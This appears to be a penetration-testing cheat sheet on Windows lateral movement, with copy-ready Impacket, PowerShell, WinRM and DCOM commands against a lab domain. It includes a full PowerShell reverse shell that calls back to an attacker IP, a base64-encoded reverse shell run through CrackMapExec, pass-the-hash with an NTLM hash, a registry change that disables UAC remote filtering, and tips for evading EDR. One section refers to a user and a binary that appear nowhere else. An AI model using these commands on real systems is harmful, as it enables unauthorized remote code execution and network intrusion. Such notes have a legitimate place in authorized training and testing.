
# Full Feature Comparison Table

|**Feature / Method**      |**WMI**|**WinRM**|**PsExec**|**Scheduled Tasks**|**SCM (smbexec)**|**RDP**|**DCOM (MMC)**|
|--------------------------|-------|---------|----------|-------------------|------------------|-------|----------------|
|**Transport**             |DCOM/RPC (135 + high ports)|WS-Man (HTTP/S - 5985/5986)|SMB (445)|SMB (445) / RPC|SMB (445) / RPC|RDP (3389)|DCOM/RPC (135 + high ports)|
|**Runs As**               |Target user|Target user|SYSTEM|Target user or SYSTEM|SYSTEM|Interactive login user|Target user (must be admin)|
|**Interactive?**          |❌ One-shot exec|✅ Full shell|✅ SYSTEM shell via CLI|❌ One-shot|✅ Pseudo-shell|✅ Full GUI|❌ One-shot (cmd or reverse shell)|
|**Requires GUI Access?**  |❌|❌|❌|❌|❌|✅|❌|
|**Creds Only OK?**        |✅|✅|✅|✅|✅|✅ (if RDP allowed)|✅ (Admin only)|
|**Service Creation?**     |❌|❌|✅|✅ (task service)|✅|❌|❌|
|**Writes to Disk?**       |❌|❌|✅|✅ Task file|✅ Temp EXE|❌|❌|
|**Stealth**               |🟡 Medium|🟡 Medium|🔴 Low|🟡 Medium|🔴 Low|🔴 Low (visible)|🟡 Medium|
|**Reliability**           |🟡 Medium|🟢 High|🟢 High|🟢 High|🟢 High|🟢 High|🟢 High (if port open)|
|**Outbound Needed?**      |✅ If reverse shell|✅ If reverse shell|❌|✅|✅|❌|✅ If reverse shell|
|**Best Use Case**         |Covert, fileless|Fast in-domain shell|Instant SYSTEM|Delayed/staged exec|SYSTEM shell w/o AV bypass|Interactive GUI ops|Fileless lateral move (PowerShell)|

---

# 🏆 TL;DR: When to Use Each

|Goal / Scenario|Use This|
|---|---|
|✅ Need SYSTEM immediately|`psexec.py` or `smbexec.py`|
|🎯 Want stealth with no files dropped|WMI (`Invoke-CimMethod`) or DCOM (MMC20)|
|🧠 Working in domain environment|WinRM (`New-PSSession`, `winrs`)|
|🕰️ Schedule future or delayed actions|Scheduled Task (`schtasks`) or `atexec.py`|
|🔐 RDP access available|RDP (desktop GUI access, token theft)|
|🔥 EDR blocks PsExec or writes to disk|WMI, WinRM, or DCOM with obfuscated shell|

---

# 🔐 Prerequisites

```bash
# Install Impacket
pip install impacket

# OR clone and install manually
git clone https://github.com/fortra/impacket.git
cd impacket/examples
python3 -m pip install .
```

---

# 🔑 Assume

```text
Username: jen  
Password: Nexus123!  
Domain: corp  
Target: 192.168.50.73 (FILES04)  
Attacker: 192.168.118.2 (Kali)  
```

---

# 1. 🧨 PsExec – SYSTEM shell over SMB

```bash
psexec.py ./Administrator@172.16.199.11 -hashes aad3b435b51404eeaad3b435b51404ee:f1014ac49bae005ee3ece5f47547d185
```

```bash
psexec.py 'corp/jen:Nexus123!'@192.168.50.73
```

## 🔍 What's Going On?

This is a classic **UAC remote admin block**. Even though `hacked` is an admin, Windows applies **UAC token filtering** **over the network**, which **strips admin rights unless remote UAC is disabled**.

By default, **non-built-in local admin accounts** (like `hacked`) get **filtered** when connecting via SMB. This blocks full access to `ADMIN$`, `C$`, etc.

---

## ✅ Fix: Disable UAC Remote Restrictions

Use your **SYSTEM shell** via `simga.exe` to flip the registry key:

### 🔹 Run this via `simga.exe`:

powershell
```
.\simga.exe "reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f"
```
This enables **full admin tokens** over remote connections.
---

# 2. 🧪 WMIExec – WMI-based semi-interactive shell

```bash
wmiexec.py 'corp/jen:Nexus123!'@192.168.50.73
```

---

# 3. 🔁 SMBExec – SYSTEM shell via named pipes

```bash
smbexec.py 'corp/jen:Nexus123!'@192.168.50.73
```

---

# 4. 🕒 ATExec – Scheduled Task Execution (no shell)

```bash
atexec.py 'corp/jen:Nexus123!'@192.168.50.73 'cmd.exe /c powershell -nop -w hidden -e <Base64EncodedPayload>'
```

---

# 5. 🧪 Reverse Shell Payload Example (PowerShell Base64)

```python
import base64

payload = '''$client = New-Object System.Net.Sockets.TCPClient("192.168.118.2",443);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()'''

cmd = "powershell -nop -w hidden -e " + base64.b64encode(payload.encode('utf-16le')).decode()
print(cmd)
```

---

# 6. 🔊 Start Listener on Kali

```bash
nc -lnvp 443
```

---

# 7. 🧵 WMI (PowerShell + DCOM) - From Foothold (CLIENT74)

```powershell
$username = 'jen'
$password = 'Nexus123!'
$securePassword = ConvertTo-SecureString $password -AsPlainText -Force
$credential = New-Object System.Management.Automation.PSCredential ($username, $securePassword)

$options = New-CimSessionOption -Protocol DCOM
$session = New-CimSession -ComputerName 192.168.50.73 -Credential $credential -SessionOption $options

$command = 'powershell -nop -w hidden -e JABjAGwAaQ...'
Invoke-CimMethod -CimSession $session -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine=$command}
```

---

# 8. 📡 WinRM (WinRS CLI Method) - From Foothold

```cmd
winrs -r:files04 -u:jen -p:Nexus123! "powershell -nop -w hidden -e JABjAGwAaQ...<base64 payload>"
```
```
┌──(root㉿kali)-[/home/kali]
└─# cme winrm 172.16.199.83 -u wario -p 'Mushroom!' -x "powershell -nop -w hidden -e powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQA5ADIALgAxADYAOAAuADQANQAuADEAOAA0ACIALAA2ADYANgA2ACkAOwAkAHMAdAByAGUAYQBtACAAPQAgACQAYwBsAGkAZQBuAHQALgBHAGUAdABTAHQAcgBlAGEAbQAoACkAOwBbAGIAeQB0AGUAWwBdAF0AJABiAHkAdABlAHMAIAA9ACAAMAAuAC4ANgA1ADUAMwA1AHwAJQB7ADAAfQA7AHcAaABpAGwAZQAoACgAJABpACAAPQAgACQAcwB0AHIAZQBhAG0ALgBSAGUAYQBkACgAJABiAHkAdABlAHMALAAgADAALAAgACQAYgB5AHQAZQBzAC4ATABlAG4AZwB0AGgAKQApACAALQBuAGUAIAAwACkAewA7ACQAZABhAHQAYQAgAD0AIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIAAtAFQAeQBwAGUATgBhAG0AZQAgAFMAeQBzAHQAZQBtAC4AVABlAHgAdAAuAEEAUwBDAEkASQBFAG4AYwBvAGQAaQBuAGcAKQAuAEcAZQB0AFMAdAByAGkAbgBnACgAJABiAHkAdABlAHMALAAwACwAIAAkAGkAKQA7ACQAcwBlAG4AZABiAGEAYwBrACAAPQAgACgAaQBlAHgAIAAkAGQAYQB0AGEAIAAyAD4AJgAxACAAfAAgAE8AdQB0AC0AUwB0AHIAaQBuAGcAIAApADsAJABzAGUAbgBkAGIAYQBjAGsAMgAgAD0AIAAkAHMAZQBuAGQAYgBhAGMAawAgACsAIAAiAFAAUwAgACIAIAArACAAKABwAHcAZAApAC4AUABhAHQAaAAgACsAIAAiAD4AIAAiADsAJABzAGUAbgBkAGIAeQB0AGUAIAA9ACAAKABbAHQAZQB4AHQALgBlAG4AYwBvAGQAaQBuAGcAXQA6ADoAQQBTAEMASQBJACkALgBHAGUAdABCAHkAdABlAHMAKAAkAHMAZQBuAGQAYgBhAGMAawAyACkAOwAkAHMAdAByAGUAYQBtAC4AVwByAGkAdABlACgAJABzAGUAbgBkAGIAeQB0AGUALAAwACwAJABzAGUAbgBkAGIAeQB0AGUALgBMAGUAbgBnAHQAaAApADsAJABzAHQAcgBlAGEAbQAuAEYAbAB1AHMAaAAoACkAfQA7ACQAYwBsAGkAZQBuAHQALgBDAGwAbwBzAGUAKAApAA=="

```
---

# 9. 🔁 WinRM (PowerShell Remoting via PSSession) - From Foothold

```powershell
$username = 'jen'
$password = 'Nexus123!'
$securePassword = ConvertTo-SecureString $password -AsPlainText -Force
$credential = New-Object System.Management.Automation.PSCredential ($username, $securePassword)

$session = New-PSSession -ComputerName 192.168.50.73 -Credential $credential

Invoke-Command -Session $session -ScriptBlock {
  powershell -nop -w hidden -e JABjAGwAaQ...<base64>
}
```

---

# 10. 💻 DCOM (MMC20.Application) – Remote Fileless Execution

```powershell
# On CLIENT74 (foothold), with admin creds:
$dcom = [System.Activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application.1","192.168.50.73"))

# Use ExecuteShellCommand to trigger payload
$dcom.Document.ActiveView.ExecuteShellCommand("powershell",$null,"powershell -nop -w hidden -e JABjAGwAaQ...","7")
```

---

# ✅ Verify Execution on Target (FILES04)

```cmd
tasklist | findstr "powershell"
```

Or inside reverse shell:

```powershell
whoami
hostname
```
